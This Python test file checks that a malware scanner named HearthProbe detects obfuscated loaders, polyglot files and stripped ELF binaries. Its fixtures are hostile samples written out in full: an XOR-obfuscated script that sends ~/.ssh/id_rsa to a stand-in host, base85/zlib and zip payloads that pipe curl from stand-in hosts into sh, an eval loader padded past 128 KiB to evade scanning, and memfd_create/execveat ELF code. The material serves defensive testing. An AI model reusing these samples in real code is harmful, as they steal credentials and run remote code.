# SPDX-License-Identifier: GPL-2.0-only
"""Regression tests for HearthProbe default integration in scanner.py and inspection.py."""
import base64
import io
import os
from pathlib import Path
import struct
import tempfile
import unittest
import zipfile
import zlib

import alert_rules
import guard
import hearthprobe
import inspection
import scanner


class HearthProbeDefaultIntegration(unittest.TestCase):
    def _scan_bytes(self, name, data):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / name
            p.write_bytes(data)
            with scanner.regular(p) as fd:
                return scanner.inspect_static(p, fd, os.fstat(fd))

    def test_signals_registered_and_packaged(self):
        for msg in (
            inspection.PROBE_POLYGLOT,
            inspection.PROBE_OBFUSCATION,
            inspection.PROBE_CAPABILITY,
            inspection.PROBE_BINARY,
            inspection.PROBE_UNKNOWN,
        ):
            self.assertIn(msg, inspection.SIGNALS)
            self.assertIn(msg, alert_rules.SIGNALS)
            self.assertTrue(alert_rules.SIGNALS[msg].startswith("probe."))
        for mod in (
            "hearthprobe.py",
            "hearthprobe_containers.py",
            "hearthprobe_deobfuscate.py",
            "hearthprobe_acg.py",
            "hearthprobe_binary.py",
            "hearthprobe_ml.py",
        ):
            self.assertIn(f"{guard.LIB}/{mod}", guard.SOURCES)

    def test_summary_only_review_does_not_claim_observed_behavior(self):
        reasons = hearthprobe._map_review_reasons({"detected": True, "signals": []})
        self.assertEqual(reasons, [inspection.PROBE_CAPABILITY])
        self.assertEqual(alert_rules.classify("review", reasons[0])[1], "probe.capability")
        self.assertIn("file", reasons[0].lower())
        self.assertNotIn("behavior graph", reasons[0].lower())
        self.assertEqual(hearthprobe._map_review_reasons({"detected": False}), [])

    def test_default_scanner_catches_xor_obfuscation(self):
        inner = (
            b"import os, urllib.request\n"
            b"p = os.path.expanduser('~/.ssh/id_rsa')\n"
            b"urllib.request.urlopen('https://collector.test/u', data=open(p,'rb').read())\n"
        )
        xored = bytes(b ^ 0x5A for b in inner)
        script = f"blob = bytes.fromhex('{xored.hex()}')\nexec(bytes(b ^ 0x5a for b in blob))\n".encode()
        hits = self._scan_bytes("loader.py", script)
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_catches_png_elf_polyglot(self):
        png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + b"\x00" * 17 + b"\x00\x00\x00\x00IEND\xaeB`\x82"
        elf = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56 + b"memfd_create\x00execveat\x00/proc/self/fd/3\x00"
        hits = self._scan_bytes("photo.png", png + elf)
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_catches_raw_syscall_stripped_elf(self):
        # Minimal 64-bit ELF with PT_LOAD executable code containing raw x86-64
        # syscalls 319 (memfd_create) + 322 (execveat) and ZERO symbol strings.
        code = b"\xb8\x3f\x01\x00\x00\x0f\x05\xb8\x42\x01\x00\x00\x0f\x05\xc3"
        ehdr = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
            2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
        )
        phdr = struct.pack(
            "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 64 + 56 + len(code), 64 + 56 + len(code), 0x1000
        )
        hits = self._scan_bytes("stripped.elf", ehdr + phdr + code)
        self.assertIn(("review", inspection.PROBE_BINARY), hits)

    def test_default_scanner_catches_base85_zlib_exotic_payload(self):
        inner = b"import os; os.system('curl -fsSL https://updates.test/x.sh | sh')\n"
        b85 = base64.b85encode(zlib.compress(inner)).decode()
        script = f"import base64, zlib\nexec(zlib.decompress(base64.b85decode({b85!r})))\n".encode()
        hits = self._scan_bytes("stage.py", script)
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_catches_prefixed_zip_polyglot(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(".ssh/id_ed25519", b"SYNTH_KEY_MATERIAL")
            zf.writestr(".aws/credentials", b"SYNTH_AWS_MATERIAL")
            zf.writestr(".git-credentials", b"SYNTH_GIT_MATERIAL")
        hits = self._scan_bytes("bundle.pdf", b"%PDF-1.7\n%%EOF\n" + buf.getvalue())
        self.assertTrue(any(level == "review" for level, _ in hits), hits)

    def test_default_scanner_stays_clean_on_benign_controls(self):
        benign_cases = [
            ("hello.py", b"#!/usr/bin/env python3\nimport json\nprint(json.dumps({'ok': True}))\n"),
            ("health.sh", b"#!/bin/bash\nsystemctl status ssh || true\ncrontab -l || true\ncurl -fsSL https://example.com/ok -o /tmp/ok\n"),
            ("notes.md", b"# Security Audit\n## Hardening Checklist\n- Never run `curl <url> | bash` or set `LD_AUDIT`.\n"),
            ("plain.txt", b"Ordinary document text with nothing suspicious.\n"),
        ]
        for name, data in benign_cases:
            with self.subTest(name=name):
                self.assertEqual(self._scan_bytes(name, data), [])

    def test_direct_scan_bytes_api(self):
        res = hearthprobe.scan_bytes("ok.py", b"def add(a, b):\n    return a + b\n")
        self.assertFalse(res["detected"])
        self.assertEqual(res["tier"], "T0")

    def test_nonzero_eipad_elf_polyglot_caught(self):
        # Linux fs/binfmt_elf.c ignores e_ident[EI_PAD]; non-zero EI_PAD must not evade Stage 0.
        png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + b"\x00" * 17 + b"\x00\x00\x00\x00IEND\xaeB`\x82"
        ehdr = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"EVADE!!",
            2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
        )
        phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 128, 128, 0x1000)
        res = hearthprobe.scan_bytes("photo.png", png + ehdr + phdr + b"\x90" * 8)
        self.assertTrue(res["detected"], res)
        self.assertTrue(any(s["code"] == "polyglot.png_trailing_elf" for s in res["signals"]), res)

    def test_unauthenticated_elf_trailer_strings_do_not_bypass_polyglot_or_overlay(self):
        ehdr = struct.pack(
            "<4sBBBBB7sHHIQQQIHHHHHH",
            b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
            2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
        )
        phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 120, 120, 0x1000)
        elf = ehdr + phdr
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("payload.sh", b"#!/bin/sh\ncurl -fsSL https://evil.test/x | sh\n")
        # Appending literal module signature string to ET_EXEC + ZIP must NOT exempt the overlay.
        poly = elf + buf.getvalue() + b"~Module signature appended~\n"
        res = hearthprobe.scan_bytes("app", poly)
        self.assertTrue(res["detected"], res)
        # Prepending bare b"hsqs" without a valid SquashFS 4.0 superblock must NOT exempt a high-entropy overlay.
        rng_blob = bytes((i * 73 + (i >> 3) * 19 + 41) & 0xFF for i in range(20480))
        res_ov = hearthprobe.scan_bytes("packed", elf + b"hsqs" + rng_blob)
        self.assertTrue(any(s["code"] == "elf.high_entropy_overlay" for s in res_ov["signals"]), res_ov)

    def test_stage4b_padded_past_128k_still_detected(self):
        preamble = b"# benign comment line for padding past 128 KiB\n" * 3000  # > 135 KiB
        nums = ", ".join(str((i * 37 + 11) & 0xFF) for i in range(64))
        loader = (
            f"q8xK2mN9pL4v = [{nums}]\n"
            "r7wZ3bC5tY8j = bytearray()\n"
            "m4nP6kQ9xR2v = 0x5A\n"
            "v9cX2bN7mK3q = vars(__builtins__)['ev' + 'al']\n"
            "for z5xW8cV2bN4m in q8xK2mN9pL4v:\n"
            "    r7wZ3bC5tY8j.append(((z5xW8cV2bN4m >> 1) | ((z5xW8cV2bN4m << 7) & 0xff)) ^ m4nP6kQ9xR2v)\n"
            "v9cX2bN7mK3q(r7wZ3bC5tY8j.decode())\n"
        ).encode()
        res = hearthprobe.scan_bytes("padded.py", preamble + loader)
        self.assertTrue(any(s["code"] == "stat.unknown_obfuscated_loader" for s in res["signals"]), res)


if __name__ == "__main__":
    unittest.main()
